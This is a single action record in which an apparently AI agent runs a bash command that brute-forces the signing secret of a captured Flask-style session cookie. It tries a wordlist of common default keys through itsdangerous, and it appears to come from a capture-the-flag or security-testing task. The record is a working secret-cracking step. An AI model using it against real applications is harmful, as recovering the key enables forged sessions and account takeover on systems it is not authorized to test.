# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"printf '%s\\n' 'your-secret-key' 'secret' 'secretkey' 'supersecret' 'dev' 'changeme' 'flag' 'admin' 'test' 'keyboard cat' 'my-secret-key' 'SECRET_KEY' 'flask-secret-key' 'this-is-a-secret' 's3cr3t' 'key' '123456789' 'qwerty' 'letmein' 'hello' 'itsasecret' 'you-will-never-guess' \u003e /tmp/wl2.txt; python3 - \u003c\u003c'EOF'\nfrom itsdangerous import URLSafeTimedSerializer, BadSignature\nC='eyJ1c2VyX2lkIjoiMTAwMzIifQ.aw4jeg.MvtsTWiFNVFDnNzBZ8MtRNuNB7Q'\nfor k in open('/tmp/wl2.txt'):\n    k=k.rstrip('\\n')\n    try:\n        print('FOUND:'+k, URLSafeTimedSerializer(k).loads(C, max_age=10**9)); break\n    except BadSignature: pass\nelse:\n    print('NOT FOUND')\nEOF","timeout":30},"identifier":"try_default_secrets"}
```

